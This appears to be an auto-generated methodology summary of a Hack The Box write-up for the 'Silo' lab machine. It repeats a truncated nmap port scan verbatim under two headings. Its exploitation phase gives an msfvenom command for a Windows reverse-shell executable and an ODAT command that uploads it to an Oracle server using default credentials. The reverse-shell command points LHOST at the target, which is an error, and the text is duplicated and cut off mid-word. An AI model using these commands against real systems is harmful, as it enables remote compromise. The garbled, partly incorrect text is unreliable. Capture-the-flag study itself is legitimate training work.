# silo htb

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-36AB4DB94B0678EC`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Silo/mcruz-silo.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Silo/mcruz-silo.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds 1521/tcp open oracle-tns Oracle TNS listener {target_ip}.0 (unauthorized) 47001/tcp open http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) |_http-server-header: Microsoft-HTTPAPI/2.0 |_http-title: Not Found 49152/tcp open msrpc Microsoft Windows RPC 49153/tcp open msrpc Microsoft Windows RPC 49154/tcp open msrpc Microsoft Windows RPC 49155/tcp open msrpc Microsoft Windows RPC 49158/tcp open msrpc Microsoft Windows RPC 49160/tcp open oracle-tns Oracle TNS listener (requires service name) 49161/tcp open msrpc Microsoft Windows RP

## Concept

135/tcp open msrpc Microsoft Windows RPC 139/tcp open netbios-ssn Microsoft Windows netbios-ssn 445/tcp open microsoft-ds Microsoft Windows Server 2008 R2 - 2012 microsoft-ds 1521/tcp open oracle-tns Oracle TNS listener {target_ip}.0 (unauthorized) 47001/tcp open http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP) |_http-server-header: Microsoft-HTTPAPI/2.0 |_http-title: Not Found 49152/tcp open msrpc Microsoft Windows RPC 49153/tcp open msrpc Microsoft Windows RPC 49154/tcp open msrpc Microsoft Windows RPC 49155/tcp open msrpc Microsoft Windows RPC 49158/tcp open msrpc Microsoft Windows RPC 49160/tcp open oracle-tns Oracle TNS listener (requires service name) 49161/tcp open msrpc Microsoft Windows RP

## Objective

Reproduce the documented solution for silo htb and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- EXPLOITATION

## Tools

nmap, netcat, radare2

## Phases

### exploitation: EXPLOITATION

Create the exploit with msfvenom msfvenom -p windows/x64/shell_reverse_tcp LHOST={target_ip} LPORT=5555 # EXITFUNC=thread -f exe > shell.exe Now use ODAT utlfile module to upload the exploit and externaltable to execute it ./odat.py utlfile -s {target_ip} -d XE -U scott -P tiger --putFile /Users/Administrator/ # Desktop/ exploit.exe shell.exe Create the listener on port 5555

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Silo/mcruz-silo.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Silo/mcruz-silo.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
